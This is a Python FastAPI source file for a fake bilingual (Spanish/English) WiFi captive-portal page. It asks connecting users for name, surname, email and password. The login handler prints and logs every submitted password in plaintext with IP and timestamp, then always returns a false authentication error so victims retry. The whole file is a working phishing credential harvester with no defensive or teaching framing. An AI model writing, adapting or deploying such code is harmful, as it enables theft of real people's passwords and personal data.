from fastapi import FastAPI, Request, Form
from fastapi.responses import HTMLResponse, RedirectResponse
from fastapi.templating import Jinja2Templates
import logging
from datetime import datetime

app = FastAPI()
templates = Jinja2Templates(directory="templates")

# Setup logging to print credentials to console in English
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

# Dictionary for translations (Spanish is default)
TRANSLATIONS = {
    "es": {
        "title": "Autenticación de WiFi Requerida",
        "subtitle": "Por favor, introduzca sus datos para conectarse a la red.",
        "name_label": "Nombre",
        "surname_label": "Apellido",
        "email_label": "Correo Electrónico",
        "password_label": "Contraseña",
        "submit_button": "Conectar",
        "error_title": "Error de Autenticación",
        "error_message": "No se pudo verificar su identidad. Por favor, inténtelo de nuevo.",
        "error_button": "Reintentar",
        "lang_label": "Idioma"
    },
    "en": {
        "title": "WiFi Authentication Required",
        "subtitle": "Please enter your details to connect to the network.",
        "name_label": "First Name",
        "surname_label": "Last Name",
        "email_label": "Email Address",
        "password_label": "Password",
        "submit_button": "Connect",
        "error_title": "Authentication Error",
        "error_message": "Could not verify your identity. Please try again.",
        "error_button": "Try Again",
        "lang_label": "Language"
    }
}

@app.get("/", response_class=HTMLResponse)
async def show_form(request: Request, lang: str = "es"):
    """Show the login form. Default language is Spanish (lang=es)."""
    # Validate language code, default to Spanish if invalid
    if lang not in TRANSLATIONS:
        lang = "es"
    return templates.TemplateResponse("index.html", {
        "request": request,
        "tr": TRANSLATIONS[lang],
        "current_lang": lang,
        "available_langs": list(TRANSLATIONS.keys())
    })

@app.post("/login", response_class=HTMLResponse)
async def handle_login(
    request: Request,
    nombre: str = Form(...),
    apellido: str = Form(...),
    email: str = Form(...),
    password: str = Form(...),
    lang: str = Form("es")  # Default form language is Spanish
):
    """Handle form submission, log credentials, and show an error page."""
    
    # Log credentials in ENGLISH with timestamp
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    client_ip = request.client.host if request.client else "UNKNOWN_IP"
    
    log_message = f"[{timestamp}] LOGIN ATTEMPT - IP: {client_ip} | Name: {nombre} {apellido} | Email: {email} | Password: {password}"
    print(log_message)  # Output to console
    logger.info(log_message)  # Also log via the logging system
    
    # Show the error page in the language the form was submitted in
    if lang not in TRANSLATIONS:
        lang = "es"
    
    return templates.TemplateResponse("index.html", {
        "request": request,
        "tr": TRANSLATIONS[lang],
        "current_lang": lang,
        "available_langs": list(TRANSLATIONS.keys()),
        "show_error": True  # This triggers the error message in the template
    })
